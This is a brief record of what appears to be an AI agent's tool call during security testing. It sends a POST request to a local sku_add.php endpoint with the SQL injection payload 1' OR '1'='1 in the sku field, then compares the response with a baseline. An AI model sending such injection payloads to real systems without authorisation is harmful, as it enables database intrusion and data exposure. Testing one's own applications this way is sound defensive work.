# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe body for result set differences vs baseline","directly_call_identifier":"sqli_add_logic_or","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"sku=1' OR '1'='1\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

